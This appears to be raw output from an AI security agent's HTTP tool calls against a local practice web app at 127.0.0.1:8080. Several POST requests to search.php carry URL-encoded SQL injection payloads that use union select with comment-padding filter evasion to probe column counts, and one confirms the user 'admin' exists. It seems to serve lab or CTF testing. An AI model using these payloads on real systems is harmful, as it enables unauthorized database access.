  <input type="text" class="form-control" id="username" name="username">
</div>
<button type="submit" class="btn btn-default">Validate</button>
</form>
<a href="/index.php">Back to index</a><br>

--- Request #4 ---
URL: http://127.0.0.1:8080/search.php
Path: /search.php
HTTPS: false
Status: 200
Size: 385 bytes
Duration: 15ms
request #4 packet (preview):
POST /search.php HTTP/1.1
Host: 127.0.0.1:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 14

username=admin
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1071803653.txt
Response:
HTTP/1.1 200 OK
Date: Tue, 01 Dec 2026 13:38:57 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 385

You are connected successfully!<br/> User exists: admin<br/>
<!-- The search form --> 
<form action="search.php" method="POST">
<div class="form-group">
  <label for="user">Username:</label>
  <input type="text" class="form-control" id="username" name="username">
</div>
<button type="submit" class="btn btn-default">Validate</button>
</form>
<a href="/index.php">Back to index</a><br>

--- Request #5 ---
URL: http://127.0.0.1:8080/search.php
Path: /search.php
HTTPS: false
Status: 200
Size: 372 bytes
Duration: 8ms
request #5 packet (preview):
POST /search.php HTTP/1.1
Host: 127.0.0.1:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 112

username=admin%27%2F%2A%2A%2Funion%2F%2A%2A%2Fselect%2F%2A%2A%2F1%2C2%2C3%2C4%2C5%2C6%2C7%2C8%2C9%2C10%2C11%2C12
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1841729267.txt
Response:
HTTP/1.1 200 OK
Date: Tue, 01 Dec 2026 13:38:57 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 372

You are connected successfully!<br/> No results
<!-- The search form --> 
<form action="search.php" method="POST">
<div class="form-group">
  <label for="user">Username:</label>
  <input type="text" class="form-control" id="username" name="username">
</div>
<button type="submit" class="btn btn-default">Validate</button>
</form>
<a href="/index.php">Back to index</a><br>

--- Request #6 ---
URL: http://127.0.0.1:8080/search.php
Path: /search.php
HTTPS: false
Status: 200
Size: 372 bytes
Duration: 6ms
request #6 packet (preview):
POST /search.php HTTP/1.1
Host: 127.0.0.1:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 127

username=admin%27%2F%2A%2A%2Funion%2F%2A%2A%2Fselect%2F%2A%2A%2F1%2C2%2C3%2C4%2C5%2C6%2C7%2C8%2C9%2C10%2C11%2C12%2C13%2C14%2C15
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1934424728.txt
Response:
HTTP/1.1 200 OK
Date: Tue, 01 Dec 2026 13:38:57 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 372

You are connected successfully!<br/> No results
<!-- The search form --> 
<form action="search.php" method="POST">
<div class="form-group">
  <label for="user">Username:</label>
  <input type="text" class="form-control" id="username" name="username">
</div>
<button type="submit" class="btn btn-default">Validate</button>
</form>
<a href="/index.php">Back to index</a><br>

--- Request #7 ---
URL: http://127.0.0.1:8080/search.php
Path: /search.php
HTTPS: false
Status: 200
Size: 372 bytes
Duration: 7ms
request #7 packet (preview):
POST /search.php HTTP/1.1
Host: 127.0.0.1:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 89

username=x%27%2F%2A%2A%2Funion%2F%2A%2A%2Fselect%2F%2A%2A%2F1%2C2%2C3%2C4%2C5%2C6%2C7%2C8
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2022901705.txt
Response:
HTTP/1.1 200 OK
Date: Tue, 01 Dec 2026 13:38:57 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 372

You are connected successfully!<br/> No results
<!-- The search form --> 
<form action="search.php" method="POST">
<div class="form-group">
  <label for="user">Username:</label>
  <input type="text" class="form-control" id="username" name="username">
</div>
<button type="submit" class="btn btn-default">Validate</button>
</form>
<a href="/index.php">Back to index</a><br>

--- Request #8 ---
URL: http://127.0.0.1:8080/search.php
Path: /search.php
HTTPS: false
Status: 200
Size: 372 bytes
Duration: 4ms
request #8 packet (preview):
POST /search.php HTTP/1.1
Host: 127.0.0.1:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 98

username=x%27%2F%2A%2A%2Funion%2F%2A%2A%2Fselect%2F%2A%2A%2F1%2C2%2C3%2C4%2C5%2C6%2C7%2C8%2C9%2C10
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3351286055.txt
Response:
HTTP/1.1 200 OK
Date: Tue, 01 Dec 2026 13:38:57 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 372

You are connected successfully!<br/> No results
<!-- The search form --> 
<form action="search.php" method="POST">
<div class="form-group">
  <label for="user">Username:</label>
  <input type="text" class="form-control" id="username" name="username">
</div>
<button type="submit" class="btn btn-default">Validate</button>
</form>
<a href="/index.php">Back to index</a><br>

=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /search.php | 200 | 372 | 13ms | 
2 | /search.php | 200 | 372 | 18ms | 
3 | /search.php | 200 | 372 | 20ms | 
4 | /search.php | 200 | 385 | 15ms | 
5 | /search.php | 200 | 372 | 8ms | 
6 | /search.php | 200 | 372 | 6ms | 
7 | /search.php | 200 | 372 | 7ms | 
8 | /search.php | 200 | 372 | 4ms | 

[info] multi-packet summary: requests=8, sent=8, responses=8, filtered=0, errors=0, status=map[200:8]


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/91_session_20261201_bc64f/task_react-http1270018080can_you_login_in-3MsGQ50D/tool_calls/34_do_http_request_search_dump_probe/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/91_session_20261201_bc64f/task_react-http1270018080can_you_login_in-3MsGQ50D/tool_calls/34_do_http_request_search_dump_probe/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/91_session_20261201_bc64f/task_react-http1270018080can_you_login_in-3MsGQ50D/tool_calls/34_do_http_request_search_dump_probe/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/91_session_20261201_bc64f/task_react-http1270018080can_you_login_in-3MsGQ50D/tool_calls/34_do_http_request_search_dump_probe/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/91_session_20261201_bc64f/task_react-http1270018080can_you_login_in-3MsGQ50D/tool_calls/34_do_http_request_search_dump_probe/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/91_session_20261201_bc64f/task_react-http1270018080can_you_login_in-3MsGQ50D/tool_calls/34_do_http_request_search_dump_probe/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/91_session_20261201_bc64f/task_react-http1270018080can_you_login_in-3MsGQ50D/tool_calls/34_do_http_request_search_dump_probe/manifest.json)
